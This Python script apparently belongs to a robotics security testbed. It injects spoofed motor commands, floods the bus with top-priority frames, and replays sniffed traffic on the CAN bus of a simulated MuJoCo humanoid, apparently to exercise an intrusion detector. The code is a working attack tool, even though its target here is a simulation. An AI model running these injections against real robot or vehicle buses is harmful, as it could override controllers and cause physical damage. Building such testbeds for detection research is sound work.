#!/usr/bin/env python3
"""
CAN attacks against the MuJoCo Humanoid environment — the Humanoid analogue of cyberattacks_module.py.

Run in its own terminal against an already-up environment (./mujoco_up.sh). Reads the shared bus
config from .can_env automatically, same as the CARLA attack script finds vcan0.

    python3 humanoid_cyberattacks.py --attack spoof  --p-des 2.2      # fabrication: pull joint to target
    python3 humanoid_cyberattacks.py --attack dos --hz 0              # flood as fast as possible
    python3 humanoid_cyberattacks.py --attack replay --capture 2      # sniff 2s, then replay it

Because the bridge drives physics from whatever is on the bus, spoof/replay visibly move the joint
in the MuJoCo viewer; dos saturates the bus. mujoco_ids_monitor.py flags all three by cadence.
"""
import argparse
import os
import time

import can
import cantools

from can_transport import open_bus
from humanoid.protocol import JOINTS

REPO_DIR = os.path.dirname(os.path.abspath(__file__))


def spoof(bus, db, args):
    """Fabrication: inject a MIT command so the joint tracks the attacker's setpoint."""
    n = args.joint
    msg = db.get_message_by_name(f"{n}_MIT_CMD")
    frame = can.Message(arbitration_id=msg.frame_id, is_extended_id=False,
                        data=msg.encode({f"{n}_MIT_P_DES": args.p_des, f"{n}_MIT_V_DES": 0.0,
                                         f"{n}_MIT_KP": args.kp, f"{n}_MIT_KD": args.kd, f"{n}_MIT_T_FF": 0.0}))
    print(f"[attack:spoof] {n}_MIT_CMD id=0x{msg.frame_id:X} p_des={args.p_des}rad kp={args.kp} @ {args.hz:.0f}Hz")
    _flood(bus, [frame], args)


def dos(bus, db, args):
    """Denial of service: flood the bus with the highest-priority frame (id 0x000)."""
    frame = can.Message(arbitration_id=0x000, data=bytes(8), is_extended_id=False)
    print(f"[attack:dos] flooding id=0x000 @ {args.hz:.0f}Hz")
    _flood(bus, [frame], args)


def replay(bus, db, args):
    """Replay: passively record real frames, then retransmit them — valid frames, wrong time."""
    print(f"[attack:replay] sniffing {args.capture:.0f}s ...")
    captured, t0 = [], time.monotonic()
    while time.monotonic() - t0 < args.capture:
        m = bus.recv(timeout=0.5)
        if m is not None:
            captured.append(can.Message(arbitration_id=m.arbitration_id, data=m.data, is_extended_id=m.is_extended_id))
    if not captured:
        print("[attack:replay] nothing captured (is the environment up?)"); return
    print(f"[attack:replay] replaying {len(captured)} frames @ {args.hz:.0f}Hz")
    _flood(bus, captured, args)


def _flood(bus, frames, args):
    period = 1.0 / args.hz if args.hz > 0 else 0.0   # --hz 0 == max rate, no pacing
    sent, t0 = 0, time.perf_counter()
    try:
        while not args.duration or time.perf_counter() - t0 < args.duration:
            for fr in frames:
                bus.send(fr); sent += 1
            if period:
                time.sleep(period)
    except KeyboardInterrupt:
        pass
    print(f"\n[attack] sent {sent} frames")


ATTACKS = {"spoof": spoof, "dos": dos, "replay": replay}


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--attack", choices=ATTACKS, required=True)
    ap.add_argument("--dbc", default=os.path.join(REPO_DIR, "data", "humanoid.dbc"))
    ap.add_argument("--hz", type=float, default=200.0, help="injection rate (0 = max rate, for DoS)")
    ap.add_argument("--duration", type=float, default=0.0,
                    help="seconds to run (default 0 = until Ctrl+C, like yes-carla-can)")
    ap.add_argument("--joint", default=JOINTS[0].name,
                    help=f"[spoof] target joint name (default {JOINTS[0].name})")
    ap.add_argument("--p-des", type=float, default=2.2, help="[spoof] target position (rad)")
    ap.add_argument("--kp", type=float, default=60.0, help="[spoof] stiffness (higher overpowers the master)")
    ap.add_argument("--kd", type=float, default=1.0, help="[spoof] damping")
    ap.add_argument("--capture", type=float, default=2.0, help="[replay] seconds to sniff first")
    args = ap.parse_args()

    db = cantools.database.load_file(args.dbc)
    bus = open_bus()
    print(f"[attack] bus={bus.channel_info}")
    try:
        ATTACKS[args.attack](bus, db, args)
    finally:
        bus.shutdown()


if __name__ == "__main__":
    main()
